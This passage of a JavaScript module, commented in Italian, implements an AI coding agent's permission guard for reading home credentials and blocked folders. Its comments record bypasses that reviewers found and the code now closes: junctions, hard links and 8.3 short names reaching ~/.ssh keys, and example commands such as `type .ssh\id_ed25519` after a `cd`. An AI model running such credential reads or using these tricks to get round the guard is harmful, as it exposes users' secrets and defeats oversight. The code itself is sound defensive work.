       `cd /c/…` dopo il primo ne ha tre (`\c\…` sui due dischi correnti, e `c:`): le cartelle restano al massimo QUATTRO per
       spostamento, perché il lavoro di chi chiama (un posto per cartella) non cresca senza fine. */
    const mai = uniche.filter((p) => !cartelle.some((q) => q.toLowerCase() === p.toLowerCase()));
    if (mai.length === 0) continue;
    if (spostamenti >= TETTO_DEGLI_SPOSTAMENTI || cartelle.length + mai.length > 4 * TETTO_DEGLI_SPOSTAMENTI) { troppe = true; break; }
    spostamenti += 1;
    for (const p of mai) {
      cartelle.push(p);
      const disco = discoDi(p);
      if (disco) dischi.add(disco);
    }
  }
  return { dischi: [...dischi], cartelle, troppe };
}

/** I posti (assoluti, senza doppioni) in cui Windows può aprire `scritto`: vedi il commento qui sopra. Il primo è la cartella della sessione. */
function postiPossibili(scritto, { cartella, luoghi = null, casa = null, seguiIlCd = false, radiceDelDisco = luoghi !== null } = {}) {
  const conCartella = typeof cartella === 'string' && cartella !== '';
  const senzaDisco = /^[\\/](?![\\/])/u.test(scritto);
  const relativoAlDisco = /^([A-Za-z]):(?![\\/])(.*)$/su.exec(scritto);
  const posti = [];
  const metti = (p) => { const chiave = p.toLowerCase(); if (!posti.some((q) => q.toLowerCase() === chiave)) posti.push(p); };
  if (conCartella) metti(risolvi(cartella, scritto));
  else if (!relativoAlDisco && isAbsolute(scritto)) metti(risolvi(scritto));
  else if (!relativoAlDisco) return posti;
  if (senzaDisco) {
    metti(risolvi(scritto));
    if (luoghi) for (const disco of [discoDi(casa), ...luoghi.dischi]) if (disco) metti(risolvi(`${disco}:\\`, scritto));
  }
  /* `X:rel` dalla radice: per un comando (Git Bash, e un disco che non è quello della sessione). Un attrezzo dei file ha UNA
     lettura, `resolve(cartella, percorso)`, già messa qui sopra; chi la vuole lo stesso (la lettura delle credenziali, che nella
     0.2.1 leggeva `X:rel` solo così: mai una carta in meno) lo dice con `radiceDelDisco`. */
  if (relativoAlDisco && radiceDelDisco) metti(risolvi(`${relativoAlDisco[1]}:\\`, relativoAlDisco[2] === '' ? '.' : relativoAlDisco[2]));
  if (luoghi && seguiIlCd && !/^[A-Za-z]:[\\/]/u.test(scritto) && !/^[\\/]{2}/u.test(scritto)) for (const da of luoghi.cartelle) metti(risolvi(da, scritto));
  return posti;
}

/** The rules of this file that `vero-percorso.mjs` needs for the 8.3 short name of a secret: passed, so the two files never import each other. */
const REGOLE_DEI_NOMI_CORTI = Object.freeze({ isPathInside, lettureDelDisco, comeDiscoLocale, conLaHomeEspansa, postiPossibili });

/*
 * ⛔ Owner 16/10/2026 notte («Il progetto vince, ma non se È la cartella», dopo la revisione CRED-RI-04 del bugfixer): un progetto
 *   aperto DENTRO una cartella di credenziali (`~/.docker/mio-progetto`, `~/.config/gh/estensione`) faceva chiedere in Full access ogni
 *   lettura e ogni `npm test`. Ciò che sta sotto la radice del progetto non conta come credenziale della casa — purché la radice stia
 *   PIÙ IN BASSO della voce dell'elenco: `~/.docker` o `~/.ssh` aperti come progetto restano credenziali. `~/.docker/config.json`, fuori
 *   dal progetto, chiede ancora. Concorrenti letti nel codice: opencode `packages/core/src/file-access.ts:93-98` (tutto ciò che sta sotto
 *   il progetto è «interno»), Codex `windows-sandbox-rs/src/setup.rs:59-72` e `:1307` (toglie la cartella anche se è il progetto: lì non
 *   si lavora), Hermes `tools/approval_detection.py:20-37` (non chiede mai per LEGGERE `~/.ssh`). È opencode più la guardia che non ha.
 * ⛔ Solo le LETTURE: le scritture restano vietate come prima (`scritturaDiUnaCredenziale`).
 */
function progettoSottoUnaCredenziale(cartella, casa) {
  if (typeof cartella !== 'string' || cartella === '' || eDiRete(cartella)) return null;
  const radice = risolvi(cartella);
  const toccata = credenzialeDellaCasaToccata(radice, casa);
  if (toccata === null || toccata.voce.split('/').length >= toccata.profondita) return null;
  return radice;
}

/*
 * ⛔ Owner 16/10/2026 notte (CLI «Chiedere sempre», desktop «Sì, anche sul desktop»): LEGGERE una credenziale della casa chiede SEMPRE,
 *   anche in Full access — l'eccezione dichiarata alla regola del 12/10 «Full access non chiede mai». I segreti del progetto (`.env`)
 *   restano liberi in Full access; scriverle resta vietato sempre (`scritturaDiUnaCredenziale`).
 * ⛔ A PAROLE, senza `realpath`: risolvere un percorso che porta in rete sarebbe un contatto prima del sì (la lezione di RETE-10). Un
 *   collegamento verso una credenziale lo trova già `motivoDaChiedere` (`→ reale` / `= candidato`): il kernel confronta anche quello.
 * @returns la segnalazione nella forma di `motivoDaChiedere`, o `null`.
 */
export function credenzialeDellaCasaLetta({ tipo, percorso, comando, cartella, home = homeDiSistema(), segreto, fsSync, statFn = statSyncNativa, elencaFn = elencaSync, discoCorti = DISCO_VERO } = {}) {
  if (typeof home !== 'string' || home === '') return null;
  const casa = risolvi(home);
  /* 0.2.9: the long spelling of the home and of the project, for a credential written by its 8.3 short name (`nomeLungoDelPosto`) */
  const disco = discoConMemoria(discoCorti);
  const casaLunga = cartellaLunga(casa, disco, isPathInside);
  const progetti = [progettoSottoUnaCredenziale(cartella, casa), progettoSottoUnaCredenziale(cartellaLunga(cartella, disco, isPathInside), casaLunga)].filter((p) => p !== null);
  const nelProgetto = (assoluto) => progetti.some((progetto) => {
    const relativo = relativoA(progetto, assoluto);
    return relativo === '' || (!relativo.startsWith('..') && !isAbsolute(relativo));
  });
  /*
   * ⛔ R7 (riverifica 3 del bugfixer, 16/10/2026 notte): un collegamento col NOME segreto (`id_ed25519`, `.npmrc` hard link verso la
   *   casa; una giunzione `ponte` → `~/.ssh` letta come `ponte/id_ed25519`) non chiedeva, perché `motivoDaChiedere` riconosce il nome e
   *   risponde senza calcolare dove porta, e qui il nome scritto stava nel progetto. Stessa falla per i nomi che segreti non sono
   *   (`gh-ponte/hosts.yml` → `~/.config/gh`). ⇒ Per ogni pezzo anche il percorso VERO (`percorsoVeroAParole`: `lstat`/`readlink`, mai
   *   aperto; `null` = porta in rete e la domanda della rete viene prima, RETE-10) e, per un file con più di un nome, la sua identità
   *   contro quelle delle credenziali della casa (`identitaDellaCasa`, la stessa degli hard link). L'esenzione del progetto vale sul
   *   percorso vero, non su quello scritto.
   */
  const fs = fsSync?.lstatSync ? fsSync : { lstatSync: lstatSyncNativa, readlinkSync: readlinkSyncNativa };
  const memoria = {};
  const veroDi = (p) => { try { return percorsoVeroAParole(p, fs); } catch { return null; } };
  /*
   * ⛔ Blocco dopo (punto 5, 04/11/2026): un comando di 200 mila caratteri con venticinquemila parole diverse costava 5-7 secondi qui, perché ogni pezzo camminava
   *   da capo tutte le cartelle sopra di sé (un `lstat` per cartella, per pezzo). Come in `segretoDiUnCollegamentoFisico` (R6): la CARTELLA si cammina una volta
   *   per comando, il nome finale con un `lstat` solo, e un nome finale che è esso stesso un collegamento si cammina per intero. Stesso percorso vero: il cammino
   *   di `percorsoVeroAParole` sulla cartella e poi sull'ultimo nome è lo stesso cammino, tagliato in due. ⛔ Una differenza sola, nel verso prudente: il tetto dei
   *   40 salti conta la cartella e l'ultimo nome separatamente, quindi una catena di collegamenti oltre i 40 salti in tutto può arrivare a un percorso dove prima
   *   si fermava. Oltre il tetto di un tratto si chiede «troppo complesso» (S3, `OLTRE_IL_TETTO`).
   */
  const cartelleVere = new Map();
  const veroDelPezzo = (assoluto) => {
    const sopra = cartellaDi(assoluto);
    if (sopra === assoluto) return veroDi(assoluto);
    if (!cartelleVere.has(sopra)) cartelleVere.set(sopra, veroDi(sopra));
    const cartellaVera = cartelleVere.get(sopra);
    if (cartellaVera === null || cartellaVera === OLTRE_IL_TETTO) return cartellaVera;
    const scritto = cartellaVera === sopra ? assoluto : join(cartellaVera, nomeBase(assoluto));
    let foglia;
    try { foglia = fs.lstatSync(scritto); } catch { return scritto; }
    return foglia.isSymbolicLink() ? veroDi(scritto) : scritto;
  };
  const casaCamminata = veroDi(casa);
  const casaVera = typeof casaCamminata === 'string' ? casaCamminata : casa;
  const grafieDellaCasa = [...new Set([casa, casaVera, casaLunga])];
  const credenziale = (p) => !nelProgetto(p) && grafieDellaCasa.some((c) => credenzialeSottoLaCasa(p, c));
  const stessoFileDiUnaCredenziale = (vero) => {
    try {
      const info = statFn(vero, { bigint: true });
      if (!info.isFile() || info.nlink < 2n || info.ino === 0n || info.size === 0n) return null;
      const trovato = identitaDellaCasa(home, { statFn, elencaFn, memoria }).get(`${info.dev}:${info.ino}`);
      return trovato && credenziale(trovato) ? trovato : null;
    } catch {
      return null;
    }
  };
  /** Dove il pezzo tocca una credenziale della casa (la descrizione per la carta), `OLTRE_IL_TETTO` se il cammino non arriva in fondo, o `null`. */
  const dentro = (pezzo) => {
    const scritto = String(pezzo ?? '').trim();
    /* tutte le letture di `/x/…` (`lettureDelDisco`): la prima che tocca una credenziale decide */
    for (const pulito of lettureDelDisco(comeDiscoLocale(scritto.replace(/^["'`]+|["'`]+$/gu, ''), home))) {
      const toccata = dentroUnaLettura(scritto, pulito);
      if (toccata !== null) return toccata;
    }
    return null;
  };
  const dentroUnaLettura = (scritto, pulito) => {
    if (pulito === '' || eDiRete(pulito)) return null;
    const espanso = conLaHomeEspansa(pulito, home);
    if (espanso === '' || espanso.includes('://') || espanso.startsWith('//')) return null;
    /* ⛔ 12/11/2026, giro 2: su Windows tutti i posti in cui il percorso può aprirsi (`postiPossibili`): la cartella della sessione,
       il disco del processo come la 0.2.1, e per un comando il disco della casa, i dischi che nomina e le cartelle in cui si
       sposta (`cd /d <casa> && type .ssh\id_ed25519`). Su OGNUNO il controllo intero: il nome, poi il percorso vero e il
       collegamento fisico. Fuori da Windows la lettura è una, quella di sempre. */
    let posti;
    /* giro unico (revisore C): la parola che sposta (`cd`, `chdir`, `sl`, `pushd`…) e le sue opzioni (`/d`, `-Path`) non sono un
       file: guardate anche nelle cartelle in cui il comando si sposta, finivano sulla carta al posto della credenziale («chdir»). */
    const seguiIlCd = !PAROLA_DELLO_SPOSTAMENTO.test(scritto) && !OPZIONE_DELLO_SPOSTAMENTO.test(scritto);
    if (process.platform === 'win32') posti = postiPossibili(espanso, { cartella, luoghi, casa, seguiIlCd, radiceDelDisco: true });
    else {
      const assoluto = /^[A-Za-z]:\//u.test(espanso) || espanso.startsWith('/') ? risolvi(espanso)
        : typeof cartella === 'string' && cartella !== '' ? risolvi(cartella, espanso) : null;
      posti = assoluto === null ? [] : [assoluto];
    }
    for (const assoluto of posti) if (credenziale(assoluto)) return scritto;
    /* 0.2.9: `SSH~1\id_rsa` is `.ssh\id_rsa`: the long name of each place gets the whole check; there but not proved, it
       asks only where the home may be: a credential of the home is nowhere else (links and hard links to it are judged below) */
    if (SEGMENTO_CORTO.test(espanso)) {
      const lunghi = posti.map((posto) => [posto, nomeLungoDelPosto(posto, { cartella, disco, isPathInside })])
        .filter(([posto, lungo]) => lungo !== undefined && (lungo !== null || puoStareSotto(posto, casaVera, disco))).map(([, lungo]) => lungo);
      for (const lungo of lunghi) if (lungo === null || credenziale(lungo)) return lungo === null ? scritto : `${scritto} = ${lungo}`;
      posti = [...posti, ...lunghi];
    }
    for (const assoluto of posti) {
      const vero = veroDelPezzo(assoluto);
      if (vero === null) continue;
      if (vero === OLTRE_IL_TETTO) return vero;
      if (vero !== assoluto && credenziale(vero)) return `${scritto} → ${vero}`;
      const trovato = stessoFileDiUnaCredenziale(vero);
      if (trovato) return `${scritto} = ${trovato}`;
    }
    return null;
  };
  /* i dischi che il comando nomina e le cartelle in cui si sposta: una volta per comando; un attrezzo dei file non ne ha */
  const luoghi = tipo === 'shell' ? luoghiDelComando(comando, { cartella, home }) : null;
  /*
   * ⛔ Decisione 155 dell'owner (04/11/2026, aggiornamento 17:02 del brief): questa funzione la chiama SOLO l'Accesso pieno, e lì la guardia
   *   dei biglietti (il comando, «troppo complesso», le parole con `.chiave`) non fa più carte: come Claude Code in `bypassPermissions`. Resta
   *   la 161: LEGGERE una credenziale di casa (`~/.ssh`, `~/.npmrc`, `~/.aws`… e `~/.talos-biglietti`, che sta nell'elenco) chiede ancora,
   *   ed è il cammino qui sotto. Fuori dall'Accesso pieno la guardia resta dov'era (`motivoDaChiedere`, S2/S5/S6 come sono).
   *   La cartella `~/.talos-biglietti` scritta come la shell la riscrive (glob, classi, nome corto 8.3) è la stessa credenziale: chiede,
   *   con la frase dei biglietti (`nominaLaCartellaDeiBiglietti`). Il nome del comando, `<porta>.chiave` da sola e «troppo complesso» no.
   *   S10 resta vero: con la risposta di `motivoDaChiedere` passata (anche `null`) la cartella si cerca solo se la guardia ha già detto
   *   «nomina»; un comando senza nessuna parola dei biglietti non rilegge niente.
   */
  const guardiaDetta = segreto === undefined ? 'nomina' : (segreto?.[ESITO_DEI_BIGLIETTI] ?? false);
  if (tipo === 'shell' && guardiaDetta === 'nomina' && nominaLaCartellaDeiBiglietti(comando)) {
    const segnalazione = segnalazioneDeiBiglietti('nomina');
    return { ...segnalazione, ...frasePerLaPersona(segnalazione, tipo), credenzialeDellaCasa: true };
  }
  /* giro 2: un comando che si sposta in più cartelle di quante se ne seguono non si sa dove legge: si chiede, col perché dei tetti */
  if (luoghi?.troppe) {
    const oltre = oltreIlTetto(String(comando).trim().slice(0, 80));
    return { ...oltre, ...frasePerLaPersona(oltre, tipo), credenzialeDellaCasa: true };
  }
  /* blocco dopo (punto 5): lo stesso pezzo una volta sola, nell'ordine in cui compare (stessa risposta, un cammino del disco per pezzo diverso) */
  const pezzi = LETTURE.has(tipo) ? [percorso] : tipo === 'shell' ? [...new Set(pezziDelComando(comando))] : [];
  /* il bersaglio vero di un collegamento, se il controllo dei segreti l'ha già trovato */
  const bersaglio = typeof segreto?.percorso === 'string' ? segreto.percorso.split(/ (?:→|=) /u).pop() : null;
  for (const pezzo of [...pezzi, ...(bersaglio ? [bersaglio] : [])]) {
    const toccata = dentro(pezzo);
    if (toccata === null) continue;
    if (toccata === OLTRE_IL_TETTO) {
      const oltre = oltreIlTetto(String(pezzo).trim());
      return { ...oltre, ...frasePerLaPersona(oltre, tipo), credenzialeDellaCasa: true };
    }
    const segnalazione = { classe: 'segreto', percorso: segreto?.percorso?.match(/ (?:→|=) /u) ? segreto.percorso : toccata };
    return { ...segnalazione, ...frasePerLaPersona(segnalazione, tipo), credenzialeDellaCasa: true };
  }
  return null;
}

export function motivoDaChiedere({ tipo, comando, percorso, cartella, home = homeDiSistema(), accessoPieno = false, elenca, puntiNascosti, orologio, fsSync, leggiTesta, discoCorti = DISCO_VERO } = {}) {
  const lettura = LETTURE.has(tipo);
  /* Una scrittura nomina UN percorso, come una lettura: niente espansione da shell. Restano fuori, per le scritture, l'esempio con una
     chiave dentro (scrivere non rivela il contenuto) e i due inneschi «fuori dalla cartella» (le scritture fuori hanno già il loro
     cancello, `scritturaFuoriDalProgetto` nel kernel). */
  const scrittura = SCRITTURE.has(tipo);
  const perPercorso = lettura || scrittura;
  const testo = perPercorso ? percorso : comando;
  if (typeof testo !== 'string' || testo.trim() === '') return null;
  const deiBiglietti = tipo === 'shell' ? nominaIlComandoDeiBiglietti(testo) : false;
  if (deiBiglietti) {
    const segnalazione = segnalazioneDeiBiglietti(deiBiglietti);
    return { ...segnalazione, ...frasePerLaPersona(segnalazione, tipo) };
  }
  /* `elenca`, `puntiNascosti` e `fsSync` (lstat/readlink) sono per le prove: in produzione valgono il disco vero e la regola del sistema operativo. */
  const nominato = nominaUnSegreto(testo, { home, cartella, espandi: !perPercorso, ...(elenca ? { elenca } : {}), ...(puntiNascosti === undefined ? {} : { puntiNascosti }), ...(orologio ? { orologio } : {}), ...(leggiTesta ? { leggiTesta } : {}) });
  if (nominato) return { ...nominato, ...frasePerLaPersona(nominato, tipo) };
  /* LINK-SEGRETO: il nome è innocuo, il file vero dietro un collegamento no (vedi `bersaglioSegretoDiUnCollegamento`). */
  const collegato = perPercorso ? bersaglioSegretoDiUnCollegamento(testo, { cartella, home, ...(fsSync ? { fsSync } : {}) }) : null;
  if (collegato) return { ...collegato, ...frasePerLaPersona(collegato, tipo) };
  /* HARD LINK (owner 16/10 notte): per la lettura e la scrittura di un file, e per ogni pezzo di un comando che sia un file */
  /*
   * ⛔ Blocco dopo (punto 5, 04/11/2026): un comando di 200 mila caratteri costava ~4 secondi qui, perché ogni pezzo camminava il disco da capo, anche lo stesso pezzo
   *   ripetuto mille volte. Ora i pezzi si guardano una volta sola (lo stesso pezzo dà la stessa risposta, e il primo che chiede resta il primo: l'insieme tiene
   *   l'ordine) e la memoria delle cartelle già camminate vale per tutto il comando, come vale già per una ricerca (R6). Stessa domanda, stesse risposte.
   */
  const pezziUnici = perPercorso ? [testo] : [...new Set(pezziDelComando(testo))];
  const memoriaDelComando = {};
  /* giro 2: i dischi che il comando nomina (`X: && …`, `cd /d X:\`), per i due inneschi che camminano il disco */
  const luoghi = perPercorso ? null : luoghiDelComando(testo, { cartella, home });
  /* 0.2.9: the 8.3 short name of a secret (`segretoDalNomeCorto`). For a command, every piece and every word as the shell reads it
     (`"My Folder\ENV~1"`, `EN^V~1`); reading outside the project by a short name is judged below, as before. */
  if (process.platform === 'win32' && /~\^?\d/u.test(testo)) {
    const disco = discoConMemoria(discoCorti);
    const scritti = perPercorso ? [testo] : [...new Set([...pezziUnici, ...paroleDellaShell(testo, { barraDiWindows: true }).map((p) => p.testo)])];
    const giudica = (nome) => motivoDaChiedere({ ...nome, tipo: perPercorso ? tipo : 'leggi', accessoPieno: true, elenca, puntiNascosti, orologio, fsSync, leggiTesta, discoCorti: disco });
    for (const scritto of scritti) {
      const corto = SEGMENTO_CORTO.test(scritto) ? segretoDalNomeCorto(scritto, { cartella, home, luoghi, disco, giudica, regole: REGOLE_DEI_NOMI_CORTI }) : null;
      if (corto) return { ...corto, ...frasePerLaPersona(corto, tipo) };
    }
  }
  if (tipo !== 'elenca') {
    for (const pezzo of pezziUnici) {
      const fisico = segretoDiUnCollegamentoFisico(pezzo, { cartella, home, luoghi, memoria: memoriaDelComando,...(fsSync?.statSync ? { statFn: fsSync.statSync } : {}), ...(fsSync?.lstatSync ? { fsSync } : {}) });
      if (fisico) return { ...fisico, ...frasePerLaPersona(fisico, tipo) };
    }
  }
  if (scrittura) return null;
  /* 14/10/2026: un file d'esempio nominato da una lettura o da un comando, con una chiave vera dentro (un elenco non apre i file). */
  if (tipo !== 'elenca') {
    for (const pezzo of pezziUnici) {
      const esempio = esempioConUnaChiave(pezzo, { cartella, home, luoghi, ...(leggiTesta ? { leggiTesta } : {}) });
      if (esempio) return { ...esempio, ...frasePerLaPersona(esempio, tipo) };
    }
  }
  for (const pezzo of lettura ? [...new Set(pezziDelComando(testo))] : pezziUnici) {
    const fuori = esceDalWorkspaceVersoUnNascosto(pezzo, { cartella, home });
    if (fuori) return { ...fuori, ...frasePerLaPersona(fuori, tipo) };
  }
  // D2: per una lettura il percorso è UNO (non un comando da spezzare), e fuori dalla cartella si chiede.
  const fuori = lettura && !accessoPieno ? letturaFuoriDalWorkspace(testo, { cartella, home }) : null;
  if (fuori) return { ...fuori, ...frasePerLaPersona(fuori, tipo) };
  return null;
}

export class PathPolicyError extends Error {
  constructor(message, code = 'PATH_NOT_ALLOWED') {
    super(message);
    this.name = 'PathPolicyError';
    this.code = code;
  }
}

export function isPathInside(rootRealPath, candidateRealPath) {
  /* ⛔ Cura 029 Kelvin: su Windows `relative` piega con `toLowerCase` (K kelvin = k); qui si confronta con le sole A-Z piegate. */
  if (process.platform === 'win32') {
    const radice = piegaAscii(resolve(rootRealPath));
    const percorso = piegaAscii(resolve(candidateRealPath));
    return percorso === radice || percorso.startsWith(radice.endsWith(sep) ? radice : radice + sep);
  }
  const difference = relative(resolve(rootRealPath), resolve(candidateRealPath));
  return difference === '' || (
    difference !== '..'
    && !difference.startsWith(`..${sep}`)
    && !isAbsolute(difference)
  );
}

/**
 * ⛔ Cura 029 Kelvin, condizione del giudice (17/12/2026): la variante per i controlli che NEGANO (cartelle bloccate, «sposta dentro
 * se stessa»). Dice «dentro» se combacia con la piega delle sole A-Z OPPURE con quella di `toLowerCase` (la più larga): NTFS piega
 * anche É/é, e una cartella bloccata «Segreti-É» non si aggira con «segreti-é». Per PERMETTERE resta `isPathInside` (solo A-Z).
 */
export function isPathInsidePerNegare(rootRealPath, candidateRealPath) {
  if (isPathInside(rootRealPath, candidateRealPath)) return true;
  if (process.platform !== 'win32') return false;
  const radice = resolve(rootRealPath).toLowerCase();
  const percorso = resolve(candidateRealPath).toLowerCase();
  return percorso === radice || percorso.startsWith(radice.endsWith(sep) ? radice : radice + sep);
}

function validateRoot(root) {
  if (typeof root !== 'string' || root.trim() === '' || root.includes('\0') || !isAbsolute(root)) {
    throw new PathPolicyError('Invalid root', 'PATH_NOT_ALLOWED');
  }
  return resolve(root);
}

function validateCandidate(candidate) {
  if (typeof candidate !== 'string' || candidate.trim() === '' || candidate.includes('\0') || isAbsolute(candidate)) {
    throw new PathPolicyError('Invalid path', 'PATH_NOT_ALLOWED');
  }
  // Windows device paths, UNC e alternate data stream non sono percorsi di
  // workspace: non devono poter cambiare semantica fra API diverse.
  if (/^(?:\\\\\?\\|\\\\\.\\|\\\\)/u.test(candidate) || /(?:^|[\\/])[^\\/]+:[^\\/]*$/u.test(candidate)) {
    throw new PathPolicyError('Special path not allowed', 'PATH_NOT_ALLOWED');
  }
  return candidate;
}

/**
 * Risolve un percorso attraverso il filesystem e verifica il containment sul
 * percorso reale, quindi anche junction/symlink che puntano fuori. Per i
 * nuovi file si può usare `allowMissing`: viene risolto il genitore reale e
 * il nome finale resta dentro la radice.
 */
export async function resolveContainedRealPath(root, candidate, options = {}) {
  const rootAbsolute = validateRoot(root);
  const relativeCandidate = validateCandidate(candidate);
  const realpathFn = options.realpathFn ?? realpath;
  let rootReal;
  try { rootReal = await realpathFn(rootAbsolute); } catch { throw new PathPolicyError('Root not readable', 'PATH_ROOT_UNREADABLE'); }
  const lexical = resolve(rootReal, relativeCandidate);
  if (!isPathInside(rootReal, lexical)) throw new PathPolicyError('Percorso fuori dall’area autorizzata', 'PATH_NOT_ALLOWED');
  let realCandidate;
  try {
    realCandidate = await realpathFn(lexical);
  } catch (error) {
    if (!options.allowMissing) throw new PathPolicyError('Path not found', 'PATH_NOT_FOUND');
    const parent = dirname(lexical);
    let parentReal;
    try { parentReal = await realpathFn(parent); } catch { throw new PathPolicyError('Parent folder not found', 'PATH_NOT_FOUND'); }
    realCandidate = join(parentReal, lexical.slice(parent.length + 1));
  }
  if (!isPathInside(rootReal, realCandidate)) throw new PathPolicyError('Percorso fuori dall’area autorizzata', 'PATH_NOT_ALLOWED');
  return realCandidate;
}

/** Apre un handle soltanto dopo il controllo realpath; il chiamante è tenuto a chiuderlo. */
export async function openContainedFile(root, candidate, flags = 'r', options = {}) {
  const realCandidate = await resolveContainedRealPath(root, candidate, options);
  const openFn = options.openFn ?? open;
  let handle;
  try { handle = await openFn(realCandidate, flags); } catch { throw new PathPolicyError('File not readable', 'PATH_OPEN_FAILED'); }
  try {
    const info = await handle.stat();
    if (!info.isFile()) throw new PathPolicyError('The path is not a file', 'PATH_NOT_FILE');
    return handle;
  } catch (error) {
    await handle.close().catch(() => {});
    if (error instanceof PathPolicyError) throw error;
    throw new PathPolicyError('File not readable', 'PATH_OPEN_FAILED');
  }
}

/*
 * ⛔⛔⛔ Owner 27/10/2026 — LE CARTELLE BLOCCATE PER UN DISPOSITIVO (contratto CONTRATTO-CARTELLE-BLOCCATE-2026-10-27, giro 2, tappa B).
 *   Una cartella revocata a un dispositivo e ancora raggiungibile da un'altra consentita diventa BLOCCATA: nei giri che quel
 *   dispositivo ha mandato, gli attrezzi dei file non la toccano. Il nega vince, a ogni livello (Accesso pieno compreso) e senza carta.
 *   - Claude Code (code.claude.com/docs/en/permissions, letto il 27/10/2026): «Deny rules apply when either the requested path or the
 *     file it resolves to matches» ⇒ si guardano TUTTI E DUE, il percorso chiesto e quello vero (giunzioni e collegamenti).
 *   - Hermes (`agent/file_safety.py:280-305`, clone 2026-10-22): per realpath, uguale o per prefisso COL separatore
 *     (`resolved.startswith(realpath(p) + os.sep)`): «Documenti2» non sta dentro «Documenti».
 *   ⛔ Un percorso il cui percorso vero non si riesce a dire (un anello, un accesso negato mentre si risolve) in un giro con dei blocchi
 *     si RIFIUTA: chiuso a guasto, mai lasciato passare.
 *   ⛔ Nella casa Linux i percorsi sono di Linux: `/mnt/c/…` si confronta come `C:\…`, a parole (dichiarato).
 */
const suWindows = process.platform === 'win32';
/*
 * ⛔ Revisione del blocco 11, A-R1 (27/10/2026): nella casa Linux `cat /mnt/c/…/Utenti/./Documenti/segreto.txt` (e con `//`) NOMINAVA la
 *   bloccata e usciva 0 col contenuto, perché il confronto a parole non toglieva `.`, `..` e le barre doppie; e al contrario
 *   `…/Documenti/../libero.txt`, che esce dalla bloccata, si rifiutava. Un percorso di Linux (comincia con «/») si NORMALIZZA prima del
 *   confronto, a parole come Codex (`codex-rs/utils/absolute-path/src/absolutize.rs:26-38`, `normalize_path`: «Component::CurDir => {}»,
 *   «Component::ParentDir => { normalized.pop(); }») — `path.posix.normalize` fa lo stesso e unisce le barre doppie
 *   (nodejs.org/api/path.html, letto il 27/10/2026: «resolving '..' and '.' segments and replacing multiple separators with a single
 *   … separator. Trailing separators are preserved»: la barra in coda la toglie `perConfronto`). Si tiene solo se ne esce un
 *   `/mnt/<lettera>`: ogni altro «/…» resta com'era, e i percorsi di Windows non passano di qui (li normalizza già `resolve`).
 */
function percorsoLinuxNormalizzato(grezzo) {
  if (!grezzo.startsWith('/')) return grezzo;
  const normale = posix.normalize(grezzo);
  return /^\/mnt\/[A-Za-z](\/|$)/u.test(normale) ? normale : grezzo;
}
const perConfronto = (p) => {
  let s = String(p).replaceAll('/', '\\');
  const m = /^\\mnt\\([A-Za-z])(\\|$)/u.exec(s);
  if (m) s = `${m[1]}:\\${s.slice(m[0].length)}`;
  s = s.replace(/\\+$/u, '');
  if (/^[A-Za-z]:$/u.test(s)) s += '\\';
  return suWindows || m ? s.toLowerCase() : String(p).replace(/\/+$/u, '') || '/';
};
function dentroOUguale(percorso, radice) {
  const p = perConfronto(percorso);
  const r = perConfronto(radice);
  if (p === r) return true;
  const sep = p.includes('\\') || r.includes('\\') ? '\\' : '/';
  return p.startsWith(r.endsWith(sep) ? r : r + sep);
}

/* Un livello sopra una chiave di `perConfronto`, o `null` in cima */
function sopraDi(chiave) {
  const sep = chiave.includes('\\') ? '\\' : '/';
  const i = chiave.lastIndexOf(sep);
  if (i === -1 || chiave === sep) return null;
  const su = i === 0 ? sep : chiave.slice(0, i);
  const radice = /^[a-z]:$/u.test(su) ? su + sep : su;
  return radice === chiave ? null : radice;
}

/**
 * Molti percorsi contro molti nomi, senza disco: lo stesso confronto di `dentroOUguale`, una voce di `Set` alla volta. N2 del Mobile (01/11/2026): il confronto nome per nome andava su disco a ogni
 * coppia, e 1000 rinomine per 100 file fermavano Node 80 s. `contiene`: il percorso è uno dei nomi, o una cartella che ne contiene uno. `sotto`: è uno dei nomi, o sta dentro uno di loro.
 */
export function indiceDeiNomi(nomi) {
  const esatti = new Set();
  const conAntenati = new Set();
  for (const nome of nomi) {
    esatti.add(perConfronto(nome));
    for (let su = perConfronto(nome); su !== null && !conAntenati.has(su); su = sopraDi(su)) conAntenati.add(su);
  }
  return {
    contiene: (percorso) => conAntenati.has(perConfronto(percorso)),
    sotto: (percorso) => { for (let su = perConfronto(percorso); su !== null; su = sopraDi(su)) if (esatti.has(su)) return true; return false; },
  };
}

/**
 * La cartella bloccata che contiene `percorso` (relativo alla cartella della sessione, o assoluto): `{ radice }`, oppure
 * `{ radice, irrisolvibile: true }` se il percorso vero non si sa dire, oppure `null`. Senza blocchi, `null` senza toccare il disco.
 */
export function bloccataDa(percorso, { cartella, bloccati, realpathFn = realpathVero } = {}) {
  return bloccataDaUnPezzo(percorso, { cartella, bloccati, realpathFn }, null);
}
/** `luoghi`: per il pezzo di un comando, i dischi che il comando nomina (`luoghiDelComando`); `null` per un attrezzo dei file. */
function bloccataDaUnPezzo(percorso, { cartella, bloccati, realpathFn }, luoghi) {
  if (!Array.isArray(bloccati)) return null;
  const radici = bloccati.filter((b) => typeof b === 'string' && b !== '');
  if (radici.length === 0) return null;
  const intero = typeof percorso === 'string' && percorso.trim() !== '' ? percorso : '.';
  /* 31/10/2026 (Mobile, provato sul nucleo): `leggi` apre il percorso così com'è, e con gli spazi tolti un blocco su « sopra/segreta»
     guardava un'altra cartella. Node non toglie niente (ENOENT su «segreta./k.txt», misurato), ma un comando sì: cmd e PowerShell passano
     dalle regole di Win32, che tolgono punti e spazi da ogni pezzo. Si guardano tutte le forme, e ogni forma fa nome e percorso vero. */
  for (const forma of grafieDelPercorso(intero)) {
    const esito = bloccataInUnaForma(forma, { cartella, radici, realpathFn, luoghi });
    if (esito) return esito;
  }
  return null;
}

/**
 * Le grafie con cui un percorso si può aprire davvero: com'è scritto (spazi esterni tolti, poi intero), con `~` all'inizio letto
 * come la casa, e su Windows con punti e spazi finali di ogni pezzo tolti (regole di Win32). 16/12/2026, revisione dei nomi corti:
 * Node non espande `~` né toglie i punti (ENOENT su «giunz.», misurato), le shell sì: `echo x> progetto\giunz.\a.txt` (cmd) e
 * `Set-Content progetto\giunz.\c.txt` (PowerShell) sono finiti nella destinazione della giunzione, fuori dal progetto; e un blocco
 * su `~\Downloads` lasciava passare `~\Downloads\x`. Chi decide guarda TUTTE le forme. `~utente` e `~` in mezzo non si espandono.
 */
export function grafieDelPercorso(percorso, { casa = homeDiSistema(), piattaforma = process.platform } = {}) {
  const intero = String(percorso ?? '');
  const forme = [intero.trim(), intero];
  if (typeof casa === 'string' && casa !== '') {
    for (const f of [intero.trim(), intero]) if (/^~(?=$|[\\/])/u.test(f)) forme.push(casa + f.slice(1));
  }
